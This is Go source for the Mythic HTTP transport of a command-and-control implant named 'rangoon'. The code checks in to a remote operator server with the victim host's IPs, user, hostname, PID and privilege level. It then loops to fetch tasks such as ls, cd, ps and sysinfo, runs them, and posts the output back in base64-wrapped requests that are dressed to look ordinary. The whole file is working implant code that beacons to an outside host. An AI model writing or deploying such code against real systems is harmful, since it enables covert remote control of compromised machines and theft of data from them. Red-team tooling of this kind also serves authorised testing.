package implant

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	neturl "net/url"
	"os"
	"runtime"
	"strconv"
	"strings"
	"time"

	"rangoon/internal/config"
	"rangoon/internal/protocol"
)

type mythicCheckinRequest struct {
	Action       string   `json:"action"`
	UUID         string   `json:"uuid"`
	IPs          []string `json:"ips,omitempty"`
	OS           string   `json:"os,omitempty"`
	User         string   `json:"user,omitempty"`
	Host         string   `json:"host,omitempty"`
	PID          int      `json:"pid,omitempty"`
	Architecture string   `json:"architecture,omitempty"`
	Domain       string   `json:"domain,omitempty"`
	Integrity    int      `json:"integrity_level,omitempty"`
	ProcessName  string   `json:"process_name,omitempty"`
}

type mythicCheckinResponse struct {
	Action string `json:"action"`
	ID     string `json:"id"`
	Status string `json:"status"`
	Error  string `json:"error,omitempty"`
}

type mythicGetTaskingRequest struct {
	Action      string           `json:"action"`
	TaskingSize int              `json:"tasking_size"`
	Responses   []mythicResponse `json:"responses,omitempty"`
}

type mythicGetTaskingResponse struct {
	Action string       `json:"action"`
	Tasks  []mythicTask `json:"tasks"`
	Status string       `json:"status,omitempty"`
	Error  string       `json:"error,omitempty"`
}

type mythicTask struct {
	ID         string `json:"id"`
	Command    string `json:"command"`
	Parameters string `json:"parameters"`
}

type mythicResponse struct {
	TaskID     string `json:"task_id"`
	UserOutput string `json:"user_output,omitempty"`
	Status     string `json:"status,omitempty"`
	Completed  bool   `json:"completed"`
}

func (a *agent) runMythicHTTP() error {
	payloadUUID := strings.TrimSpace(config.MythicPayloadUUID)
	if payloadUUID == "" {
		return fmt.Errorf("mythic-http requires config.MythicPayloadUUID; build with -payload-uuid")
	}

	callbackUUID, err := a.mythicCheckin(payloadUUID)
	if err != nil {
		return fmt.Errorf("mythic checkin: %w", err)
	}
	a.sid = callbackUUID

	var pending []mythicResponse
	for {
		tasks, err := a.mythicGetTasking(callbackUUID, pending)
		if err != nil {
			time.Sleep(a.currentSleep())
			continue
		}
		pending = nil
		for _, task := range tasks {
			if task.Command == "die" || task.Command == "exit" {
				pending = append(pending, mythicResponse{
					TaskID:     task.ID,
					UserOutput: "exiting",
					Status:     "success",
					Completed:  true,
				})
				_, _ = a.mythicGetTasking(callbackUUID, pending)
				return nil
			}
			rangoonTask, err := rangoonTaskFromMythic(task)
			if err != nil {
				pending = append(pending, mythicResponse{
					TaskID:     task.ID,
					UserOutput: err.Error(),
					Status:     "error: invalid task",
					Completed:  true,
				})
				continue
			}
			pending = append(pending, mythicResponseFromRangoon(Execute(rangoonTask, a)))
		}
		a.sleepFor()
	}
}

func (a *agent) mythicCheckin(payloadUUID string) (string, error) {
	meta := collectMeta(a)
	pid, _ := strconv.Atoi(meta.PID)
	req := mythicCheckinRequest{
		Action:       "checkin",
		UUID:         payloadUUID,
		IPs:          splitMetaAddrs(meta.Addrs),
		OS:           meta.OS,
		User:         meta.Username,
		Host:         meta.Hostname,
		PID:          pid,
		Architecture: mythicArch(meta.Arch),
		Integrity:    mythicIntegrityLevel(),
		ProcessName:  os.Args[0],
	}

	var resp mythicCheckinResponse
	if err := a.mythicPost(payloadUUID, req, &resp); err != nil {
		return "", err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return "", fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return "", fmt.Errorf("status %q", resp.Status)
	}
	if resp.ID == "" {
		return "", fmt.Errorf("checkin response missing callback id")
	}
	return resp.ID, nil
}

func (a *agent) mythicGetTasking(callbackUUID string, responses []mythicResponse) ([]mythicTask, error) {
	req := mythicGetTaskingRequest{
		Action:      "get_tasking",
		TaskingSize: -1,
		Responses:   responses,
	}
	var resp mythicGetTaskingResponse
	if err := a.mythicPost(callbackUUID, req, &resp); err != nil {
		return nil, err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return nil, fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return nil, fmt.Errorf("status %q", resp.Status)
	}
	return resp.Tasks, nil
}

func (a *agent) mythicPost(outerUUID string, msg any, out any) error {
	body, err := mythicPackPlaintext(outerUUID, msg)
	if err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, mythicEndpoint(a.url), bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "text/plain")
	dressRequest(req)

	resp, err := a.client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return err
	}
	_, err = mythicUnpackPlaintext(respBody, out)
	return err
}

func mythicPackPlaintext(outerUUID string, msg any) ([]byte, error) {
	outerUUID = strings.TrimSpace(outerUUID)
	if len(outerUUID) != 36 {
		return nil, fmt.Errorf("Mythic UUID must be 36 characters, got %d", len(outerUUID))
	}
	j, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}
	raw := append([]byte(outerUUID), j...)
	out := make([]byte, base64.StdEncoding.EncodedLen(len(raw)))
	base64.StdEncoding.Encode(out, raw)
	return out, nil
}

func mythicUnpackPlaintext(body []byte, out any) (string, error) {
	body = bytes.TrimSpace(body)
	raw := make([]byte, base64.StdEncoding.DecodedLen(len(body)))
	n, err := base64.StdEncoding.Decode(raw, body)
	if err != nil {
		return "", err
	}
	raw = raw[:n]
	if len(raw) < 36 {
		return "", fmt.Errorf("Mythic response shorter than UUID prefix")
	}
	outerUUID := string(raw[:36])
	if err := json.Unmarshal(raw[36:], out); err != nil {
		return "", err
	}
	return outerUUID, nil
}

func mythicEndpoint(rawURL string) string {
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return strings.TrimRight(rawURL, "/") + "/agent_message"
	}
	if parsed.Path == "" || parsed.Path == "/" {
		parsed.Path = "/agent_message"
	}
	return parsed.String()
}

func rangoonTaskFromMythic(task mythicTask) (protocol.Task, error) {
	args, err := rangoonArgsFromMythic(task.Command, task.Parameters)
	if err != nil {
		return protocol.Task{}, err
	}
	return protocol.Task{ID: task.ID, Cmd: task.Command, Args: args}, nil
}

func rangoonArgsFromMythic(command string, rawParams string) ([]string, error) {
	rawParams = strings.TrimSpace(rawParams)
	if rawParams == "" || rawParams == "{}" {
		if command == "ls" {
			return []string{"."}, nil
		}
		return nil, nil
	}

	var params map[string]any
	if strings.HasPrefix(rawParams, "{") {
		if err := json.Unmarshal([]byte(rawParams), &params); err != nil {
			return nil, fmt.Errorf("parse %s parameters: %w", command, err)
		}
	} else {
		params = map[string]any{"raw": rawParams}
	}

	switch command {
	case "info", "sysinfo", "pwd", "ps", "exit":
		return nil, nil
	case "ls":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			path = "."
		}
		return []string{path}, nil
	case "cd":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			return nil, fmt.Errorf("cd requires path")
		}
		return []string{path}, nil
	case "sleep":
		seconds := stringParam(params, "seconds")
		jitter := stringParam(params, "jitter")
		if seconds == "" {
			raw := strings.Fields(stringParam(params, "raw"))
			if len(raw) > 0 {
				seconds = raw[0]
			}
			if len(raw) > 1 {
				jitter = raw[1]
			}
		}
		if seconds == "" {
			return nil, fmt.Errorf("sleep requires seconds")
		}
		if jitter == "" {
			return []string{seconds}, nil
		}
		return []string{seconds, jitter}, nil
	default:
		return nil, fmt.Errorf("unsupported Mythic MVP command: %s", command)
	}
}

func mythicResponseFromRangoon(result protocol.Result) mythicResponse {
	resp := mythicResponse{TaskID: result.TaskID, Completed: true}
	if result.Error != "" {
		resp.Status = "error: " + result.Error
		resp.UserOutput = result.Error
		return resp
	}
	resp.Status = "success"
	resp.UserOutput = result.Data
	return resp
}

func stringParam(params map[string]any, key string) string {
	v, ok := params[key]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case float64:
		if t == float64(int64(t)) {
			return strconv.FormatInt(int64(t), 10)
		}
		return strconv.FormatFloat(t, 'f', -1, 64)
	case bool:
		return strconv.FormatBool(t)
	default:
		return strings.TrimSpace(fmt.Sprint(t))
	}
}

func splitMetaAddrs(raw string) []string {
	var out []string
	for _, part := range strings.Split(raw, ",") {
		part = strings.TrimSpace(part)
		if part != "" {
			out = append(out, part)
		}
	}
	return out
}

func mythicArch(arch string) string {
	switch arch {
	case "amd64":
		return "x64"
	case "386":
		return "x86"
	default:
		return arch
	}
}

func mythicIntegrityLevel() int {
	if runtime.GOOS != "windows" && os.Geteuid() == 0 {
		return 4
	}
	return 2
}
